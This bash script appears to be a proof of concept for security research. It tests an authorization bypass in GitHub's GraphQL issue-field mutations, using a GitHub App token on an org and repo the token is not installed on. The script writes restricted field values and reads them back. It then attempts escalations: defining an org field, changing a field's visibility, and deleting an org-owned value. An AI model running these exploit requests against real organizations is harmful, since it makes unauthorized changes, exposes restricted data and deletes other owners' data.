#!/bin/bash
# ACT phase: non-member GitHub App installation token (github-actions[bot]) writes
# ORG_ONLY issue-field values on tooforg/public-test-repo#167, a repo it is NOT
# installed on and whose org it is not a member of.
API="https://api.github.com"; AUTH="Authorization: Bearer ${GH_TOKEN}"
gq () { echo "===== GQL $1 ====="; echo "-- request:"; cat /tmp/q.json; echo; echo "-- response:";
  curl -sS -w "\nHTTP_STATUS:%{http_code}\n" -X POST "$API/graphql" -H "$AUTH" -H "Content-Type: application/json" -d @/tmp/q.json
  echo "===== END GQL $1 ====="; }
mk () { jq -nc --arg q "$1" '{query:$q}' > /tmp/q.json; }

echo "############ A0  actor identity + proof of NO grant on tooforg ############"
mk '{viewer{login __typename}}'; gq A0
echo "-- REST org endpoint as this same token (expect 403 integration):"
curl -sS -w "\nHTTP_STATUS:%{http_code}\n" "$API/orgs/tooforg/issue-fields" -H "$AUTH" -H "Accept: application/vnd.github+json"
echo "-- REST write twin on the SAME row (expect 403 integration):"
echo '[{"field_id":40471270,"value":"High"}]' > /tmp/w.json
curl -sS -w "\nHTTP_STATUS:%{http_code}\n" -X PUT "$API/repos/tooforg/public-test-repo/issues/167/issue-field-values" -H "$AUTH" -H "Accept: application/vnd.github+json" -H "Content-Type: application/json" -d @/tmp/w.json

echo "############ A1  THE ACT: GraphQL setIssueFieldValue as the non-member ############"
mk 'mutation{setIssueFieldValue(input:{issueId:"I_kwDORspX2c8AAAABLRgHCQ",issueFields:[{fieldId:"IFSS_kgDOAmmK5g",singleSelectOptionId:"IFSSO_kgDOBDibLQ"},{fieldId:"IFSS_kgDOAmmK6Q",singleSelectOptionId:"IFSSO_kgDOBDibMA"},{fieldId:"IFD_kgDOAmmK5w",dateValue:"2085-11-26"},{fieldId:"IFD_kgDOAmmK6A",dateValue:"2019-11-15"}]}){clientMutationId}}'
gq A1

echo "############ A2  attacker-side readback through the leaky resolver ############"
mk '{repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){number title issueFieldValues(first:20){totalCount nodes{__typename ... on IssueFieldSingleSelectValue{id name value field{__typename ... on IssueFieldSingleSelect{name visibility}}} ... on IssueFieldDateValue{id value field{__typename ... on IssueFieldDate{name visibility}}}}}}}}'
gq A2

echo "############ A3  escalation: can the non-member DEFINE an org field? ############"
mk 'mutation{createIssueField(input:{ownerId:"O_kgDOEBWenw",name:"NONMEMBER-PROBE-DELETEME",dataType:SINGLE_SELECT,visibility:ALL,singleSelectOptions:[{name:"x",color:GRAY}]}){issueField{__typename ... on IssueFieldSingleSelect{id name visibility}}}}'
gq A3

echo "############ A4  escalation: flip ORG_ONLY -> ALL on an existing definition ############"
mk 'mutation{updateIssueField(input:{issueFieldId:"IFSS_kgDOAmmK5g",visibility:ALL}){issueField{__typename ... on IssueFieldSingleSelect{id name visibility}}}}'
gq A4

echo "############ A5  escalation: DELETE a value the org owns (issue #166) ############"
mk 'mutation{setIssueFieldValue(input:{issueId:"I_kwDORspX2c8AAAABLRX_mA",issueFields:[{fieldId:"IFSS_kgDOAmmK5g",delete:true}]}){clientMutationId}}'
gq A5
mk '{repository(owner:"tooforg",name:"public-test-repo"){issue(number:166){issueFieldValues(first:20){totalCount nodes{__typename}}}}}'
gq A5r
echo "ALL PROBES DONE"
